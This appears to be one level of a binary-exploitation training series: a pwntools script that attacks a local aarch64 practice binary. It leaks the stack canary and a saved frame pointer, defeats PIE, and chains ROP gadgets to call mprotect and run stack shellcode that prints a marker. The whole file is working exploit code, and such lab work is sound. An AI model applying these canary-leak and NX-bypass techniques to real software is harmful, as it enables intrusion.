"""mprotect で NX を外してスタックを実行する（Lv17）。"""

from .common import *  # noqa: F401,F403

from . import marker as stage_marker

def run_level17() -> bool:
    """mprotect で NX を実行時に外す。

    Lv3 は「NX があるとスタックのコードは動かない」で終わったが、ROP で
    mprotect(page, 0x1000, 7) を呼べば外せる。3 引数は既存のガジェットで足りる。
    スタックのページアドレスは Lv6 のリーク（保存 x29）から分かる。
    """
    elf = ELF("./hello_aarch64_read", checksec=False)
    # グローバルの arch に頼らない（import 順でアセンブラが変わる。T432）。
    with context.local(arch="aarch64", os="linux"):
        sc = asm("""
            adr x1, msg
            mov x0, #1
            mov x2, #22
            mov x8, #64
            svc #0
            mov x0, #0
            mov x8, #93
            svc #0
        msg:
            .ascii "PWNED_MPROTECT_AARCH64"
        """)

    for attempt in range(1, 16):
        io = process("./hello_aarch64_read", stdout=PIPE)
        io.send(b"A" * 256 + b"\x41")                       # canary の LSB 以外を漏らす
        l1 = recv_leak(io)
        if len(l1) < 270:
            io.close(); continue
        leak = l1[257:]
        if len(leak) < 13:
            io.close(); continue
        canary = b"\x00" + leak[:7]
        x29 = int.from_bytes(leak[7:13], "little")          # 保存 x29 = buf+264
        io.send(b"A" * 256 + b"\x41" + canary[1:] + b"B" * 8)  # こんどは x30 まで届かせる
        l2 = recv_leak(io)[272:]
        if len(l2) < 6:
            io.close(); continue
        pie = pie_from_ret(elf, int.from_bytes(l2[:6], "little"))
        if pie & 0xFFF or pie == 0:
            io.close(); continue

        # mprotect はページ単位なので、チェーンがページ境界を跨ぐ場合に備えて
        # 次のページも一緒に外す。跨いでいなければ 2 回目は ENOMEM で無害。
        page = x29 & ~0xFFF
        g = lambda n: pie + elf.symbols[n]

        def args(p):
            return (p64(p) + p64(g("gadget_set_x1")) + p64(0x1000)
                    + p64(g("gadget_set_x2")) + p64(7)
                    + p64(g("gadget_set_x8")) + p64(226))      # __NR_mprotect

        chain = (p64(g("gadget_set_x0")) + args(page) + p64(g("gadget_svc_next"))
                 + p64(g("gadget_set_x0")) + p64(0)             # ldp が 16 バイト食うぶんの埋め
                 + args(page + 0x1000)
                 + p64(g("gadget_svc_jmp_sp")) + sc)
        log.success(f"page={page:#x} pie={pie:#x} sc={x29 - 264 + 272 + len(chain) - len(sc):#x} (attempt {attempt})")
        io.send(b"A" * 256 + canary + b"B" * 8 + chain)
        # vuln() は read が 0 を返すまでループするので、EOF を送らないと戻ってこない
        io.shutdown("send")
        out = io.recvall(timeout=5).decode(errors="replace")
        print(out[-160:])
        return stage_marker(17) in out  # 文字列はシェルコード内にあるので台帳からは作れない
    return False


def run() -> bool:
    return run_level17()
